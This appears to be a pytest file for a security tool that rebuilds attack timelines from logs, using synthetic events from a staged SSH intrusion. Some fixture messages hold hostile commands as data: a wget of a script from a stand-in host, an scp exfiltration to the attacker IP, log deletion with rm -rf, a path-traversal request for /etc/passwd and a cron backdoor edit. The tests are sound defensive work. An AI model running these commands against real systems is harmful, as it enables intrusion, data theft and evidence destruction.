"""
tests/test_timeline.py — Comprehensive unit and DB tests for attack timeline reconstruction.

Covers Prompt 5 requirements:
  - Complete multi-stage attack sequences (all supported stages)
  - Incomplete attack sequences (never invents unsupported stages)
  - Missing timestamps (no fabrication; marked unresolved & uncertain)
  - Timezone normalization & string timestamp formats
  - Duplicate timestamps & uncertain ordering vs correlation-resolved ordering
  - Multiple simultaneous attacks (strict per-incident isolation)
  - Overlapping concurrent event chains (branch preservation without forcing fake links)
  - Unclassified events
  - Duplicate events deduplication
  - Idempotent DB regeneration without duplicate AttackTimeline rows
"""

from __future__ import annotations

from datetime import datetime, timedelta, timezone

import pytest
from sqlalchemy import create_engine, text
from sqlalchemy.orm import sessionmaker
from sqlalchemy.pool import StaticPool

from backend.schemas.schemas import (
    AttackIncidentCreate,
    AttackIncidentRead,
    LogEventCreate,
    LogEventRead,
)
from config import EventType, LogSource, Severity
from correlation.correlator import CorrelationEdge, CorrelationType
from database import crud
from database.database import Base
from database.migrations import run_migrations
from timeline.reconstructor import (
    AttackStage,
    build_timeline_output,
    classify_attack_stage_detailed,
    normalize_timestamp,
    reconstruct_and_store_timeline,
    reconstruct_timeline,
    timeline_to_summary_stats,
)


@pytest.fixture
def db_session():
    engine = create_engine(
        "sqlite:///:memory:",
        connect_args={"check_same_thread": False},
        poolclass=StaticPool,
    )
    Base.metadata.create_all(bind=engine)
    Session = sessionmaker(bind=engine, autocommit=False, autoflush=False)
    session = Session()
    try:
        yield session
    finally:
        session.close()
        Base.metadata.drop_all(bind=engine)


def _inc(
    attack_id: str = "inc-tl-1",
    attack_type: str = "SSH_BRUTE_FORCE",
    src: str = "203.0.113.50",
    tgt: str = "10.0.0.10",
    t0: datetime | None = None,
) -> AttackIncidentRead:
    base = t0 or datetime(2026, 9, 1, 10, 0, 0)
    return AttackIncidentRead(
        attack_id=attack_id,
        attack_type=attack_type,
        source_ip=src,
        target_ip=tgt,
        start_time=base,
        end_time=base + timedelta(seconds=120),
        event_count=20,
        severity=Severity.HIGH,
        confidence=0.95,
    )


def test_complete_attack_sequence_all_stages() -> None:
    t0 = datetime(2026, 9, 1, 10, 0, 0)
    inc = _inc(t0=t0)

    events = [
        LogEventRead(
            id="s1-recon",
            timestamp=t0 - timedelta(seconds=20),
            source_ip="203.0.113.50",
            destination_ip="10.0.0.10",
            destination_port=22,
            event_type=EventType.PORT_ACCESS,
            severity=Severity.LOW,
            log_source=LogSource.FIREWALL,
        ),
        LogEventRead(
            id="s2-cred",
            timestamp=t0 + timedelta(seconds=5),
            source_ip="203.0.113.50",
            destination_ip="10.0.0.10",
            destination_port=22,
            username="root",
            event_type=EventType.LOGIN_FAILED,
            severity=Severity.MEDIUM,
            log_source=LogSource.SSH,
        ),
        LogEventRead(
            id="s3-init",
            timestamp=t0 + timedelta(seconds=20),
            source_ip="203.0.113.50",
            destination_ip="10.0.0.10",
            destination_port=22,
            username="root",
            event_type=EventType.LOGIN_SUCCESS,
            severity=Severity.HIGH,
            log_source=LogSource.SSH,
        ),
        LogEventRead(
            id="s4-exec",
            timestamp=t0 + timedelta(seconds=30),
            source_ip="10.0.0.10",
            username="root",
            event_type=EventType.UNKNOWN,
            severity=Severity.HIGH,
            log_source=LogSource.SSH,
            message="/bin/bash -c 'wget http://bad.example/p.sh'",
        ),
        LogEventRead(
            id="s5-priv",
            timestamp=t0 + timedelta(seconds=40),
            source_ip="10.0.0.10",
            username="root",
            event_type=EventType.UNKNOWN,
            severity=Severity.CRITICAL,
            log_source=LogSource.SSH,
            message="sudo visudo executed by root",
        ),
        LogEventRead(
            id="s6-pers",
            timestamp=t0 + timedelta(seconds=50),
            source_ip="10.0.0.10",
            username="root",
            event_type=EventType.FILE_ACCESS,
            severity=Severity.HIGH,
            log_source=LogSource.SSH,
            message="Modified /etc/cron.d/backdoor and ~/.ssh/authorized_keys",
        ),
        LogEventRead(
            id="s7-lat",
            timestamp=t0 + timedelta(seconds=60),
            source_ip="10.0.0.10",
            destination_ip="10.0.0.25",
            destination_port=22,
            event_type=EventType.CONNECTION,
            severity=Severity.MEDIUM,
            log_source=LogSource.FIREWALL,
        ),
        LogEventRead(
            id="s8-coll",
            timestamp=t0 + timedelta(seconds=70),
            source_ip="10.0.0.10",
            event_type=EventType.FILE_ACCESS,
            severity=Severity.HIGH,
            log_source=LogSource.SSH,
            message="tar -czf backup.tar.gz /etc/passwd",
        ),
        LogEventRead(
            id="s9-exfil",
            timestamp=t0 + timedelta(seconds=80),
            source_ip="10.0.0.10",
            destination_ip="203.0.113.50",
            event_type=EventType.CONNECTION,
            severity=Severity.CRITICAL,
            log_source=LogSource.SSH,
            message="scp backup.tar.gz user@203.0.113.50:/tmp",
        ),
        LogEventRead(
            id="s10-impact",
            timestamp=t0 + timedelta(seconds=90),
            source_ip="10.0.0.10",
            event_type=EventType.UNKNOWN,
            severity=Severity.CRITICAL,
            log_source=LogSource.SSH,
            message="Executed rm -rf /var/log/auth.log",
        ),
    ]

    output = build_timeline_output(inc, list(reversed(events)))
    assert output["total_relevant_events"] == 10
    assert output["detected_stages"] == [
        AttackStage.RECONNAISSANCE,
        AttackStage.CREDENTIAL_ACCESS,
        AttackStage.INITIAL_ACCESS,
        AttackStage.EXECUTION,
        AttackStage.PRIVILEGE_ESCALATION,
        AttackStage.PERSISTENCE,
        AttackStage.LATERAL_MOVEMENT,
        AttackStage.COLLECTION,
        AttackStage.EXFILTRATION,
        AttackStage.IMPACT,
    ]
    assert output["timeline_confidence"] > 0.80


def test_incomplete_sequence_never_invents_stages() -> None:
    t0 = datetime(2026, 9, 1, 10, 0, 0)
    inc = _inc(t0=t0)
    events = [
        LogEventRead(
            id="f1",
            timestamp=t0 + timedelta(seconds=1),
            source_ip="203.0.113.50",
            destination_ip="10.0.0.10",
            destination_port=22,
            username="admin",
            event_type=EventType.LOGIN_FAILED,
            severity=Severity.MEDIUM,
            log_source=LogSource.SSH,
        ),
        LogEventRead(
            id="f2",
            timestamp=t0 + timedelta(seconds=3),
            source_ip="203.0.113.50",
            destination_ip="10.0.0.10",
            destination_port=22,
            username="root",
            event_type=EventType.LOGIN_FAILED,
            severity=Severity.MEDIUM,
            log_source=LogSource.SSH,
        ),
    ]

    out = build_timeline_output(inc, events)
    assert out["detected_stages"] == [AttackStage.CREDENTIAL_ACCESS]
    for disallowed in (
        AttackStage.INITIAL_ACCESS,
        AttackStage.PRIVILEGE_ESCALATION,
        AttackStage.PERSISTENCE,
        AttackStage.EXFILTRATION,
        AttackStage.IMPACT,
    ):
        assert disallowed not in out["detected_stages"]


def test_missing_timestamps_timezone_formats_and_unclassified() -> None:
    t0 = datetime(2026, 9, 1, 10, 0, 0)
    inc = _inc(t0=t0)

    # +05:30 15:30:10 equals 10:00:10 UTC
    ist_tz = timezone(timedelta(hours=5, minutes=30))
    dt_ist, was_tz = normalize_timestamp(datetime(2026, 9, 1, 15, 30, 10, tzinfo=ist_tz))
    assert dt_ist == datetime(2026, 9, 1, 10, 0, 10)
    assert was_tz is True

    dt_str, was_str_tz = normalize_timestamp("23/Sep/2026:10:00:05 +0000")
    assert dt_str == datetime(2026, 9, 23, 10, 0, 5)
    assert was_str_tz is False

    ev_ist = LogEventRead(
        id="e-ist",
        timestamp=datetime(2026, 9, 1, 15, 30, 10, tzinfo=ist_tz),
        source_ip="203.0.113.50",
        destination_ip="10.0.0.10",
        username="root",
        event_type=EventType.LOGIN_SUCCESS,
        severity=Severity.HIGH,
        log_source=LogSource.SSH,
    )
    ev_early = LogEventRead(
        id="e-utc",
        timestamp=datetime(2026, 9, 1, 10, 0, 5, tzinfo=timezone.utc),
        source_ip="203.0.113.50",
        destination_ip="10.0.0.10",
        event_type=EventType.PORT_ACCESS,
        severity=Severity.LOW,
        log_source=LogSource.FIREWALL,
    )
    ev_nots_unclass = LogEventRead(
        id="e-nots",
        timestamp=None,
        source_ip="203.0.113.50",
        event_type=EventType.UNKNOWN,
        severity=Severity.INFO,
        log_source=LogSource.UNKNOWN,
    )

    out = build_timeline_output(inc, [ev_ist, ev_nots_unclass, ev_early])
    tl = out["timeline"]
    assert [x["event_id"] for x in tl] == ["e-utc", "e-ist", "e-nots"]
    assert tl[1]["timing_status"] == "TIMEZONE_NORMALIZED"
    assert tl[1]["timestamp"] == "2026-09-01T10:00:10"
    assert tl[2]["timestamp"] is None
    assert tl[2]["timing_status"] == "MISSING_TIMESTAMP"
    assert tl[2]["ordering_uncertain"] is True
    assert tl[2]["attack_stage"] == AttackStage.UNCLASSIFIED
    assert any(
        u["event_id"] == "e-nots"
        and "missing_timestamp" in u["reasons"]
        and "unclassified_stage" in u["reasons"]
        for u in out["unresolved_events"]
    )


def test_duplicate_timestamps_uncertain_and_correlation_disambiguated() -> None:
    t0 = datetime(2026, 9, 1, 10, 0, 0)
    inc = _inc(t0=t0)

    ev_a = LogEventRead(
        id="dup-a",
        timestamp=t0,
        source_ip="203.0.113.50",
        destination_ip="10.0.0.10",
        username="root",
        event_type=EventType.LOGIN_FAILED,
        severity=Severity.MEDIUM,
        log_source=LogSource.SSH,
    )
    ev_b = LogEventRead(
        id="dup-b",
        timestamp=t0,
        source_ip="203.0.113.50",
        destination_ip="10.0.0.10",
        username="root",
        event_type=EventType.LOGIN_SUCCESS,
        severity=Severity.HIGH,
        log_source=LogSource.SSH,
    )

    # Without correlation edges -> uncertain ordering flagged
    out_unlinked = build_timeline_output(inc, [ev_b, ev_a])
    assert all(x["timing_status"] == "DUPLICATE_TIMESTAMP" for x in out_unlinked["timeline"])
    assert all(x["ordering_uncertain"] is True for x in out_unlinked["timeline"])

    # With correlation edge dup-b -> dup-a reversed priority test or dup-a -> dup-b
    edge = CorrelationEdge(
        correlation_id="c-dup",
        source_event_id="dup-a",
        target_event_id="dup-b",
        correlation_score=0.80,
        correlation_type=CorrelationType.EVENT_SEQUENCE,
        explanation="Failed login preceded successful login",
    )
    out_linked = build_timeline_output(inc, [ev_b, ev_a], correlation_edges=[edge])
    assert [x["event_id"] for x in out_linked["timeline"]] == ["dup-a", "dup-b"]
    assert all(x["ordering_uncertain"] is False for x in out_linked["timeline"])


def test_overlapping_concurrent_chains_preserve_branches_and_dedup() -> None:
    t0 = datetime(2026, 9, 1, 10, 0, 0)
    inc = _inc(t0=t0)

    c1_a = LogEventRead(
        id="c1-a",
        timestamp=t0 + timedelta(seconds=5),
        source_ip="203.0.113.50",
        destination_ip="10.0.0.10",
        username="root",
        event_type=EventType.LOGIN_FAILED,
        severity=Severity.MEDIUM,
        log_source=LogSource.SSH,
    )
    c1_b = LogEventRead(
        id="c1-b",
        timestamp=t0 + timedelta(seconds=15),
        source_ip="203.0.113.50",
        destination_ip="10.0.0.10",
        username="root",
        event_type=EventType.LOGIN_SUCCESS,
        severity=Severity.HIGH,
        log_source=LogSource.SSH,
    )
    c2_a = LogEventRead(
        id="c2-a",
        timestamp=t0 + timedelta(seconds=8),
        source_ip="203.0.113.50",
        destination_ip="10.0.0.10",
        destination_port=80,
        event_type=EventType.HTTP_REQUEST,
        severity=Severity.HIGH,
        log_source=LogSource.WEBSERVER,
        message="GET /../../../etc/passwd HTTP/1.1",
    )
    c2_b = LogEventRead(
        id="c2-b",
        timestamp=t0 + timedelta(seconds=18),
        source_ip="10.0.0.10",
        event_type=EventType.UNKNOWN,
        severity=Severity.CRITICAL,
        log_source=LogSource.WEBSERVER,
        message="/bin/sh -c id",
    )
    isolated = LogEventRead(
        id="iso-1",
        timestamp=t0 + timedelta(seconds=12),
        source_ip="203.0.113.50",
        destination_ip="10.0.0.10",
        destination_port=443,
        event_type=EventType.PORT_ACCESS,
        severity=Severity.LOW,
        log_source=LogSource.FIREWALL,
    )

    edges = [
        CorrelationEdge(
            correlation_id="e1",
            attack_id=inc.attack_id,
            source_event_id="c1-a",
            target_event_id="c1-b",
            correlation_score=0.85,
            correlation_type=CorrelationType.MULTI_ATTRIBUTE,
            explanation="SSH user root chain",
        ),
        CorrelationEdge(
            correlation_id="e2",
            attack_id=inc.attack_id,
            source_event_id="c2-a",
            target_event_id="c2-b",
            correlation_score=0.80,
            correlation_type=CorrelationType.MULTI_ATTRIBUTE,
            explanation="Web exploit chain",
        ),
    ]

    # Duplicate c1_a in input list should be deduplicated
    out = build_timeline_output(
        inc,
        [c1_b, c2_b, c1_a, isolated, c2_a, c1_a],
        correlation_edges=edges,
        relevance_scores={"c1-a": 0.9, "c1-b": 0.95, "c2-a": 0.88, "c2-b": 0.91, "iso-1": 0.72},
    )

    assert out["total_relevant_events"] == 5
    assert [x["event_id"] for x in out["timeline"]] == ["c1-a", "c2-a", "iso-1", "c1-b", "c2-b"]
    assert len(out["attack_chains"]) == 2
    branch_map = {x["event_id"]: x["branch_id"] for x in out["timeline"]}
    assert branch_map["c1-a"] == branch_map["c1-b"]
    assert branch_map["c2-a"] == branch_map["c2-b"]
    assert branch_map["c1-a"] != branch_map["c2-a"]
    assert branch_map["iso-1"] == "isolated"


def test_timeline_empty() -> None:
    inc = _inc()
    assert reconstruct_timeline(inc, []) == []
    stats = timeline_to_summary_stats([])
    assert stats["total_events"] == 0
    out = build_timeline_output(inc, [])
    assert out["total_relevant_events"] == 0
    assert out["timeline_confidence"] == 0.0


def test_multiple_simultaneous_attacks_and_idempotent_regeneration(db_session) -> None:
    t0 = datetime(2026, 9, 1, 11, 0, 0)
    crud.create_log_events_bulk(
        db_session,
        [
            LogEventCreate(
                id="sim-ev-1",
                timestamp=t0,
                source_ip="203.0.113.50",
                destination_ip="10.0.0.10",
                username="root",
                event_type=EventType.LOGIN_FAILED,
                severity=Severity.MEDIUM,
                log_source=LogSource.SSH,
            ),
            LogEventCreate(
                id="sim-ev-2",
                timestamp=t0 + timedelta(seconds=10),
                source_ip="203.0.113.50",
                destination_ip="10.0.0.10",
                username="root",
                event_type=EventType.LOGIN_SUCCESS,
                severity=Severity.HIGH,
                log_source=LogSource.SSH,
            ),
            LogEventCreate(
                id="sim-ev-3",
                timestamp=t0 + timedelta(seconds=2),
                source_ip="198.51.100.99",
                destination_ip="10.0.0.20",
                destination_port=80,
                event_type=EventType.HTTP_REQUEST,
                severity=Severity.HIGH,
                log_source=LogSource.WEBSERVER,
                message="GET /../../../etc/passwd HTTP/1.1",
            ),
        ],
    )

    inc1 = crud.create_attack_incident(
        db_session,
        AttackIncidentCreate(
            attack_id="inc-sim-1",
            attack_type="SSH_BRUTE_FORCE",
            source_ip="203.0.113.50",
            target_ip="10.0.0.10",
            start_time=t0,
            end_time=t0 + timedelta(seconds=60),
            event_count=20,
            severity=Severity.HIGH,
            confidence=0.9,
        ),
    )
    inc2 = crud.create_attack_incident(
        db_session,
        AttackIncidentCreate(
            attack_id="inc-sim-2",
            attack_type="SUSPICIOUS_WEB_REQUEST",
            source_ip="198.51.100.99",
            target_ip="10.0.0.20",
            start_time=t0,
            end_time=t0 + timedelta(seconds=60),
            event_count=1,
            severity=Severity.HIGH,
            confidence=0.9,
        ),
    )

    crud.upsert_event_relevance_batch(
        db_session,
        inc1.attack_id,
        [
            {"event_id": "sim-ev-1", "relevance_score": 0.82, "predicted_label": 1, "relevance_tier": "HIGH_RELEVANCE"},
            {"event_id": "sim-ev-2", "relevance_score": 0.94, "predicted_label": 1, "relevance_tier": "HIGH_RELEVANCE"},
        ],
    )
    crud.upsert_event_correlations(
        db_session,
        inc1.attack_id,
        [
            {
                "source_event_id": "sim-ev-1",
                "target_event_id": "sim-ev-2",
                "correlation_score": 0.85,
                "correlation_type": CorrelationType.MULTI_ATTRIBUTE,
                "explanation": "Same IP and root user",
            }
        ],
    )
    crud.upsert_event_relevance_batch(
        db_session,
        inc2.attack_id,
        [
            {"event_id": "sim-ev-3", "relevance_score": 0.89, "predicted_label": 1, "relevance_tier": "HIGH_RELEVANCE"},
        ],
    )

    out1_a = reconstruct_and_store_timeline(db_session, inc1.attack_id)
    out2 = reconstruct_and_store_timeline(db_session, inc2.attack_id)
    # Regenerate inc1 timeline to verify zero duplicate rows
    out1_b = reconstruct_and_store_timeline(db_session, inc1.attack_id)

    assert [x["event_id"] for x in out1_b["timeline"]] == ["sim-ev-1", "sim-ev-2"]
    assert [x["event_id"] for x in out2["timeline"]] == ["sim-ev-3"]
    assert len(crud.get_attack_timeline(db_session, inc1.attack_id)) == 2
    assert len(crud.get_attack_timeline(db_session, inc2.attack_id)) == 1
    assert out1_a["detected_stages"] == out1_b["detected_stages"]


def test_migration_adds_new_attack_timeline_columns_safely() -> None:
    engine = create_engine(
        "sqlite:///:memory:",
        connect_args={"check_same_thread": False},
        poolclass=StaticPool,
    )
    with engine.begin() as conn:
        conn.execute(
            text(
                "CREATE TABLE attack_timeline ("
                "id VARCHAR(36) PRIMARY KEY, "
                "attack_id VARCHAR(36) NOT NULL, "
                "event_id VARCHAR(36) NOT NULL, "
                "sequence_order INTEGER NOT NULL, "
                "timestamp DATETIME, "
                "stage VARCHAR(64) NOT NULL, "
                "mitre_tactic VARCHAR(64), "
                "relevance_score FLOAT, "
                "description TEXT NOT NULL, "
                "created_at DATETIME NOT NULL DEFAULT CURRENT_TIMESTAMP"
                ")"
            )
        )
    run_migrations(engine)
    with engine.connect() as conn:
        cols = {row[1] for row in conn.execute(text("PRAGMA table_info(attack_timeline)")).fetchall()}
    assert {"stage_confidence", "evidence_explanation", "timing_status", "ordering_uncertain", "branch_id"} <= cols
